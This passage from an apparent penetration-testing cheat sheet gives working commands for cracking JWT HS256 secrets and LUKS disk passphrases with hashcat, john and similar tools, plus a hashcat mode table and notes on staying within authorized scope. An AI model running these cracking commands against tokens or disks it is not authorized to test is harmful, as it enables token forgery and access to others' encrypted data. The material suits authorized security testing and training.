hashcat -m 16500 -a 0 jwt.txt .\wordlists\rockyou.txt
john jwt.txt --wordlist=wordlists.txt --format=HMAC-SHA256
```
3. jwt_tool dictionary mode, jwtcrack with charset length, jwt-cracker, and jwt-pwn:
```bash
python3 jwt_tool.py -d wordlists.txt
./jwtcrack eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc 1234567890 8
python3 jwt-cracker.py -jwt eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc -w wordlist.txt
jwt-cracker "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOnRydWV9.TJVA95OrM7E2cBab30RMHrHDcEfxjoYZgeFONFh7HgQ" "abcdefghijklmnopqrstuwxyz" 6
```
4. Sjord/jwtcrack (John-compatible workflow):
```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack
python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john
```

## LUKS full-disk encryption

**When to use:** You have a disk image or LUKS container and need to mount it after recovering the passphrase.

1. Check for the `bruteforce-luks` tooling or use the standard `hashcat` LUKS path:
```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```
2. Alternative dedicated tool:
```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
mount /dev/mapper/mylucksopen /mnt
```
3. Precondition: `dd` offset depends on the LUKS payload offset reported by `luksDump`; a wrong offset yields a hash that never cracks.

## Hashcat mode reference

**When to use:** To pick `-m` for a hash format.

| Mode | Hash | Group |
|---|---|---|
| 0 | MD5 | raw |
| 100 | SHA1 | raw |
| 900 | MD4 | raw |
| 5100 | Half MD5 | raw |
| 10800 | SHA-384 | raw |
| 1400 | SHA-256 | raw |
| 1700 | SHA-512 | raw |
| 500 | md5crypt `$1$` | OS |
| 3200 | bcrypt `$2*$` | OS |
| 7400 | sha256crypt `$5$` | OS |
| 1800 | sha512crypt `$6$` | OS |
| 3000 | LM | OS |
| 1000 | NTLM | OS |
| 16500 | JWT HS256 | web |
| 13600 | ZIP `$zip2$` | archive |
| 14600 | LUKS | disk |
| 13100 | Kerberoast `krb5tgs` | Kerberos |
| 9400 / 9500 / 9600 | Office 2007 / 2010 / 2013 | document |
| 9700 / 9800 | legacy `$oldoffice$0/1` / `$oldoffice$3/4` | document |

## Operational hygiene

**When to use:** At the end of every brute-force engagement.

1. Store every successful credential in one encrypted file; stop spraying an account the moment it succeeds.
2. Delete plaintext wordlist artifacts, debug files, and potfiles containing plaintext if the engagement ends.
3. Record tool, command, target, and timestamp for each finding so the result is reproducible and defensible.
4. Do not use recovered credentials beyond the authorized scope; rotate and notify through the engagement's reporting channel.
